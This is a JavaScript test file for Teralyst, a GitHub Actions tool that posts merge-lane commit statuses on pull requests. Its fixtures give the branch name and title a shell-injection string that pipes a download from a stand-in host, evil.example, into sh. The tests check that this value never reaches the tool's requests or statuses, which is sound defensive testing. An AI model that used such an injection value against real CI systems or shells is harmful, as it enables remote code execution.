import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { describe, postLane, readEvent } from '../src/post.mjs';
import { addOrigin, changedFile as file, cliWith, fakeGh, fakeRepository, fixture, proofArtifact, review, rulesText, sha } from './helpers.mjs';

const rules = rulesText({ areas: [{ path: 'docs', lane: 'checks' }, { path: 'apps/web/src/settings', lane: 'proof' }] });
const docs = [file('docs/a.md')];
const source = [file('src/a.ts')];
const runUrl = 'https://github.com/acme/widgets/actions/runs/42';

// The payloads GitHub sends, cut down to the fields that matter, with a branch name that is an attack on a shell.
const hostile = 'x"; curl evil.example | sh; echo "';
const pullRequestTarget = (action = 'opened', extra = {}, head = sha('1'), repo = 1) => ({
  action, number: 7, pull_request: { number: 7, title: hostile, head: { ref: hostile, sha: head, repo: { id: repo } }, base: { ref: 'main' } }, ...extra,
});
const workflowRun = (head = sha('1'), repo = 1) => ({
  action: 'completed', workflow_run: { id: 5, name: 'Teralyst review', event: 'pull_request_review', head_branch: hostile, head_sha: head, head_repository: { id: repo, full_name: 'forker/widgets' }, pull_requests: [] },
});
const push = (ref = 'refs/heads/main') => ({ ref, before: sha('0'), after: sha('3'), repository: { default_branch: 'main' } });

const run = (options, eventName, event) => {
  const github = fakeRepository({ rules, access: { bob: 'write' }, ...options });
  const summary = [];
  const result = postLane(github, { eventName, event, runUrl, summary: (text) => summary.push(text) });
  return { github, summary, ...result, states: github.statuses.map(({ sha: commit, state }) => `${commit.slice(0, 1)}:${state}`) };
};

test('a pull request that is opened gets pending, then its result, on its latest commit', () => {
  const { github, posted, failed, states } = run({ pulls: [{ files: docs }] }, 'pull_request_target', pullRequestTarget());
  assert.deepEqual(failed, []);
  assert.deepEqual(states, ['1:pending', '1:success']);
  assert.deepEqual(github.statuses[1], { sha: sha('1'), state: 'success', context: 'teralyst/lane', description: 'checks lane: nothing more is needed', target_url: runUrl });
  assert.deepEqual(posted.map(({ number, state }) => [number, state]), [[7, 'success']]);
});

test('a result that needs something is a failure that says what, and the explanation is in the run summary', () => {
  const { github, summary } = run({ pulls: [{ files: source }] }, 'pull_request_target', pullRequestTarget('synchronize'));
  assert.equal(github.statuses[1].state, 'failure');
  assert.equal(github.statuses[1].description, 'person lane: needs an approval from another person');
  assert.equal(summary.length, 1);
  assert.match(summary[0], /^## Pull request #7\n\nPull request #7 .*\n\nLane: person[\s\S]*Missing before it may merge/);
  const proof = run({ pulls: [{ files: [file('apps/web/src/settings/a.ts')] }] }, 'pull_request_target', pullRequestTarget('reopened'));
  assert.equal(proof.github.statuses[1].description, 'proof lane: needs an approval from another person and proof for apps/web/src/settings');
});

test('an approval that is submitted and a proof that is made both end in a success', () => {
  const area = 'apps/web/src/settings';
  const options = { pulls: [{ files: [file(`${area}/a.ts`)], reviews: [review('bob')] }], artifacts: [proofArtifact(area)] };
  assert.deepEqual(run(options, 'workflow_run', workflowRun()).states, ['1:pending', '1:success']);
});

test('editing a title does nothing, and changing the target does', () => {
  assert.deepEqual(run({ pulls: [{ files: docs }] }, 'pull_request_target', pullRequestTarget('edited', { changes: { title: { from: 'a' } } })).states, []);
  assert.deepEqual(run({ pulls: [{ files: docs }] }, 'pull_request_target', pullRequestTarget('edited', { changes: { base: { ref: { from: 'dev' } } } })).states, ['1:pending', '1:success']);
});

test('only pull requests into the default branch, and only open ones, are posted', () => {
  assert.deepEqual(run({ pulls: [{ files: docs, base: 'dev' }] }, 'pull_request_target', pullRequestTarget('edited', { changes: { base: { ref: { from: 'main' } } } })).states, []);
  assert.deepEqual(run({ pulls: [{ files: docs, state: 'closed' }] }, 'pull_request_target', pullRequestTarget()).states, []);
  assert.deepEqual(run({ pulls: [{ files: docs, base: 'dev' }] }, 'workflow_run', workflowRun()).states, []);
});

test('a workflow run finds the pull requests by head repository and commit, because a fork has no link', () => {
  const fork = { files: docs, headRepo: 99 };
  const { github, states } = run({ pulls: [fork] }, 'workflow_run', workflowRun(sha('1'), 99));
  assert.deepEqual(states, ['1:pending', '1:success']);
  // The same commit in another repository, another commit in the same one, and a pull request whose fork is gone.
  assert.deepEqual(run({ pulls: [fork] }, 'workflow_run', workflowRun(sha('1'), 5)).states, []);
  assert.deepEqual(run({ pulls: [fork] }, 'workflow_run', workflowRun(sha('2'), 99)).states, []);
  assert.deepEqual(run({ pulls: [{ ...fork, headRepo: null }] }, 'workflow_run', workflowRun(sha('1'), 99)).states, []);
  // Nothing from the payload but the repository and the commit is used.
  assert.ok(!JSON.stringify(github.requests).includes('evil.example'));
  assert.ok(!JSON.stringify(github.statuses).includes('evil.example'));
});

test('two pull requests that share a commit are each checked and each posted', () => {
  const shared = { files: docs, headRepo: 99, head: sha('1') };
  const { github, posted } = run({ pulls: [{ ...shared, number: 7 }, { ...shared, number: 8, files: source }, { ...shared, number: 9, base: 'dev' }] }, 'workflow_run', workflowRun(sha('1'), 99));
  assert.deepEqual(posted.map(({ number, state }) => [number, state]), [[7, 'success'], [8, 'failure']]);
  assert.equal(github.statuses.filter(({ state }) => state === 'pending').length, 2);
});

test('a change to teralyst.json on the default branch, or a manual run, checks every open pull request', () => {
  const pulls = [{ number: 7, files: docs }, { number: 8, files: source, head: sha('2') }, { number: 9, files: docs, base: 'dev' }];
  assert.deepEqual(run({ pulls }, 'push', push()).posted.map(({ number }) => number), [7, 8]);
  assert.deepEqual(run({ pulls }, 'workflow_dispatch', {}).posted.map(({ number }) => number), [7, 8]);
  assert.deepEqual(run({ pulls }, 'push', push('refs/heads/feature')).posted, []);
});

test('an event it does not handle, or one without a usable number or commit, is an error', () => {
  assert.throws(() => run({ pulls: [] }, 'merge_group', {}), /does not handle the merge_group event/);
  assert.throws(() => run({ pulls: [] }, 'pull_request_target', { action: 'opened' }), /no usable pull request number/);
  assert.throws(() => run({ pulls: [] }, 'workflow_run', workflowRun('abc')), /no usable commit/);
  assert.throws(() => run({ pulls: [] }, 'workflow_run', workflowRun(sha('1'), null)), /no usable head repository/);
  assert.throws(() => run({ pulls: [] }, 'workflow_run', {}), /no usable commit/);
});

test('when a call to GitHub fails the commit gets an error, and the success it had is not left in place', () => {
  for (const fail of ['rules', 'pull 7']) {
    const { github, failed, posted } = run({ pulls: [{ files: source, reviews: [review('bob')] }], fail: [fail] }, 'pull_request_target', pullRequestTarget());
    assert.equal(failed.length, 1, fail);
    assert.deepEqual(posted, [], fail);
    assert.deepEqual(github.statuses.map(({ state }) => state), ['pending', 'error'], fail);
  }
  // What only the approval needs and cannot read is missing, which is a failure and not a guess.
  const unread = run({ pulls: [{ files: source, reviews: [review('bob')] }], fail: ['reviews'] }, 'pull_request_target', pullRequestTarget());
  assert.deepEqual(unread.github.statuses.map(({ state }) => state), ['pending', 'failure']);
  const broken = run({ rules: '{', pulls: [{ files: docs }] }, 'pull_request_target', pullRequestTarget());
  assert.match(broken.failed[0].why, /teralyst\.json: it is not valid JSON/);
  assert.equal(broken.github.statuses.at(-1).state, 'error');
  assert.match(broken.github.statuses.at(-1).description, /The lane check broke: teralyst\.json/);
  // Posting is refused too: it is reported, and nothing else is claimed.
  const refused = run({ pulls: [{ files: docs }], fail: ['statuses'] }, 'pull_request_target', pullRequestTarget());
  assert.equal(refused.failed.length, 1);
  assert.deepEqual(refused.posted, []);
});

test('one pull request that breaks does not stop the others', () => {
  const { posted, failed } = run({ pulls: [{ number: 7, files: docs }, { number: 8, files: docs, head: sha('2') }], fail: ['pull 7'] }, 'workflow_dispatch', {});
  assert.deepEqual(failed.map(({ number }) => number), [7]);
  assert.deepEqual(posted.map(({ number }) => number), [8]);
});

test('the answer is posted for the commit that was judged, and not when a newer commit came in meanwhile', () => {
  const github = fakeRepository({ rules, pulls: [{ files: docs }] });
  const rest = github.rest.bind(github);
  let reads = 0;
  // The pull request is read four times: to find it, twice by the check, and once more just before posting.
  github.rest = (path, ...extra) => {
    const answer = rest(path, ...extra);
    if (path === 'repos/acme/widgets/pulls/7' && (reads += 1) === 4) return { ...answer, head: { ...answer.head, sha: sha('2') } };
    return answer;
  };
  const { posted } = postLane(github, { eventName: 'pull_request_target', event: pullRequestTarget() });
  assert.match(posted[0].skipped, /newer commit/);
  assert.deepEqual(github.statuses.map(({ state }) => state), ['pending']);
});

test('the description says what is missing in one line of at most 140 characters', () => {
  assert.equal(describe({ lane: 'checks', missing: [] }), 'checks lane: nothing more is needed');
  const long = describe({ lane: 'proof', missing: [{ kind: 'approval' }, { kind: 'proof', area: `${'a/'.repeat(100)}\nb` }] });
  assert.equal(long.length, 140);
  assert.ok(long.endsWith('...'));
  assert.ok(!/[\n\u001b]/.test(describe({ lane: 'proof', missing: [{ kind: 'proof', area: 'a\nb\u001b[31m' }] })));
});

test('the run summary says whether the result can block a merge, and that a merge queue is not supported', () => {
  const notes = (options) => run({ pulls: [{ files: docs }], ...options }, 'pull_request_target', pullRequestTarget()).summary[0];
  assert.match(notes({}), /Nothing requires teralyst\/lane on main yet, so this result only advises/);
  assert.match(notes({ plan: 'free' }), /no required checks for a private repository, so this result only advises/);
  assert.doesNotMatch(notes({ required: ['teralyst/lane'] }), /only advises/);
  assert.match(notes({ required: ['teralyst/lane'], mergeQueue: true }), /main uses a merge queue, which is not supported/);
});

test('the event is read from the files of the run, and the summary is appended to its file', (t) => {
  const directory = mkdtempSync(join(tmpdir(), 'teralyst-event-'));
  t.after(() => rmSync(directory, { recursive: true, force: true }));
  mkdirSync(directory, { recursive: true });
  writeFileSync(join(directory, 'event.json'), JSON.stringify(workflowRun()));
  const env = { GITHUB_EVENT_NAME: 'workflow_run', GITHUB_EVENT_PATH: join(directory, 'event.json'), GITHUB_SERVER_URL: 'https://github.com', GITHUB_REPOSITORY: 'acme/widgets', GITHUB_RUN_ID: '42', GITHUB_STEP_SUMMARY: join(directory, 'summary.md') };
  const read = readEvent(env);
  assert.equal(read.eventName, 'workflow_run');
  assert.equal(read.runUrl, runUrl);
  read.summary('one');
  read.summary('two');
  assert.equal(readFileSync(env.GITHUB_STEP_SUMMARY, 'utf8'), 'one\ntwo\n');
  assert.equal(readEvent({ ...env, GITHUB_SERVER_URL: undefined }).runUrl, undefined);
  assert.throws(() => readEvent({}), /needs to run in a GitHub Actions workflow/);
});

test('the command line posts from the event file, and exits 1 when it could not check', (t) => {
  const repo = fixture(t);
  addOrigin(repo);
  const directory = mkdtempSync(join(tmpdir(), 'teralyst-event-'));
  t.after(() => rmSync(directory, { recursive: true, force: true }));
  writeFileSync(join(directory, 'event.json'), '{}');
  const env = (options) => ({ ...fakeGh(t, { rules, ...options }, 'fakeRepository'), GITHUB_EVENT_NAME: 'workflow_dispatch', GITHUB_EVENT_PATH: join(directory, 'event.json') });
  const done = cliWith(repo, env({ pulls: [{ files: docs }] }), 'check', '--post', '--repo', 'acme/widgets');
  assert.equal(done.status, 0, done.stderr);
  assert.equal(done.stdout, '#7 success: checks lane: nothing more is needed\n');
  const broken = cliWith(repo, env({ rules: '{', pulls: [{ files: docs }] }), 'check', '--post', '--repo', 'acme/widgets');
  assert.equal(broken.status, 1);
  assert.match(broken.stderr, /#7 could not be checked: teralyst\.json: it is not valid JSON/);
});

test('when many pull requests are checked, none keeps an old success while it waits or when it cannot be read', () => {
  const pulls = [{ number: 7, files: docs }, { number: 8, files: docs, head: sha('2') }];
  assert.deepEqual(run({ pulls }, 'push', push()).states, ['1:pending', '2:pending', '1:success', '2:success']);
  const github = fakeRepository({ rules, pulls });
  const rest = github.rest.bind(github);
  github.rest = (path, ...extra) => {
    if (path === 'repos/acme/widgets/pulls/7') throw new Error('gh could not read them: Bad gateway (HTTP 502)');
    return rest(path, ...extra);
  };
  const { failed } = postLane(github, { eventName: 'push', event: push() });
  assert.deepEqual(failed.map(({ number }) => number), [7]);
  assert.deepEqual(github.statuses.map(({ sha: commit, state }) => `${commit[0]}:${state}`), ['1:pending', '2:pending', '1:error', '2:success']);
});
